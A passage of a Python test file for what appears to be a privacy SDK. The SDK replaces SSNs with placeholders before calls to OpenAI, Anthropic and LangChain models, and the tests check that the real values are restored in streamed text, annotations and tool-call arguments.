    out = h.item({"type": "response.output_text.delta", "delta": LAST, "logprobs": [], **RESPONSE_AT})
    out += h.item({"type": end, **ENDS[end]})
    assert out[-1]["type"] == end
    assert "".join(e["delta"] for e in out[:-1]) == LAST
    assert h.end() == []


def test_an_annotation_in_a_stream_is_restored():
    from taintward.sdk.integrations.llm_clients import _ResponseEvents
    ev = {"type": "response.output_text.annotation.added", "annotation_index": 0, **RESPONSE_AT,
          "annotation": {"type": "file_citation", "file_id": "f1", "filename": "<SSN_1>.txt", "index": 3}}
    (out,) = _ResponseEvents(_map()).item(ev)
    assert out["annotation"] == {**ev["annotation"], "filename": f"{SSN}.txt"}
    assert ev["annotation"]["filename"] == "<SSN_1>.txt"


@pytest.mark.parametrize("end", ["content_block_stop", "message_delta", "message_stop"])
def test_the_held_text_of_claude_comes_before_the_event_that_ends_it(end):
    from taintward.sdk.integrations.llm_clients import _AnthropicEvents
    h = _AnthropicEvents(_map())
    out = h.item({"type": "content_block_start", "index": 0, "content_block": {"type": "text", "text": ""}})
    out += h.item({"type": "content_block_delta", "index": 0, "delta": {"type": "text_delta", "text": LAST}})
    out += h.item({"type": end, **({"index": 0} if end == "content_block_stop" else {}),
                   **({"delta": {"stop_reason": "end_turn"}} if end == "message_delta" else {})})
    assert out[-1]["type"] == end
    assert "".join(e["delta"]["text"] for e in out[1:-1]) == LAST
    assert h.end() == []


def _lc_model(pieces, sent):
    from langchain_core.language_models.chat_models import BaseChatModel
    from langchain_core.messages import AIMessage
    from langchain_core.outputs import ChatGeneration, ChatGenerationChunk, ChatResult

    class Fake(BaseChatModel):
        @property
        def _llm_type(self):
            return "fake"

        def _generate(self, messages, stop=None, run_manager=None, **kw):
            sent.append(repr(messages))
            return ChatResult(generations=[ChatGeneration(message=AIMessage("all <SSN_1>"))])

        def _stream(self, messages, stop=None, run_manager=None, **kw):
            sent.append(repr(messages))
            for p in pieces:
                yield ChatGenerationChunk(message=p)
    if pieces is None:
        Fake._stream = BaseChatModel._stream  # cannot stream: falls back to invoke
    return Fake()


def _merge(chunks):
    full = chunks[0]
    for c in chunks[1:]:
        full = full + c
    return full


@needs_langchain
class TestLangChainStreams:
    def test_stream_is_restored(self, ward, otel):
        from langchain_core.messages import AIMessageChunk
        pieces = [AIMessageChunk(content=c) for c in ["Your <SS", "N_1> is", " fine"]] + [
            AIMessageChunk(content="", tool_call_chunks=[
                {"name": "lookup", "args": '{"ssn": "<SS', "id": "t1", "index": 0}]),
            AIMessageChunk(content="", tool_call_chunks=[
                {"name": None, "args": 'N_1>"}', "id": None, "index": 0}])]
        sent = []
        model = ward.protect_langchain_model(_lc_model(pieces, sent))
        with ward.run():
            chunks = list(model.stream(ASK))
        full = _merge(chunks)
        assert all(SSN not in s for s in sent)
        assert full.content == f"Your {SSN} is fine"
        assert full.tool_calls[0]["args"] == {"ssn": SSN}
        assert chunks[-1].chunk_position == "last" and chunks[-1].content == "fine"
        (a,) = llm_spans(otel[1])
        assert "Your <SSN_1> is fine" in a["gen_ai.output.messages"]

    def test_astream_content_blocks_are_restored(self, ward, otel):
        from langchain_core.messages import AIMessageChunk
        pieces = [AIMessageChunk(content=[{"type": "text", "text": t, "index": 0}])
                  for t in ["Hi <SS", "N_1", "> there"]] + [
            AIMessageChunk(content=[{"type": "input_json_delta", "index": 1,
                                     "partial_json": j}]) for j in ['{"ssn": "<SSN', '_1>"}']]
        model = ward.protect_langchain_model(_lc_model(pieces, []))

        async def go():
            with ward.run():
                return [c async for c in model.astream(ASK)]
        full = _merge(asyncio.run(go()))
        assert full.content[0]["text"] == f"Hi {SSN} there"
        assert json.loads(full.content[1]["partial_json"]) == {"ssn": SSN}
        assert len(llm_spans(otel[1])) == 1

    def test_model_that_cannot_stream_is_restored_with_one_span(self, ward, otel):
        model = ward.protect_langchain_model(_lc_model(None, []))
        with ward.run():
            out = list(model.stream(ASK))
        assert [m.content for m in out] == [f"all {SSN}"]
        assert len(llm_spans(otel[1])) == 1
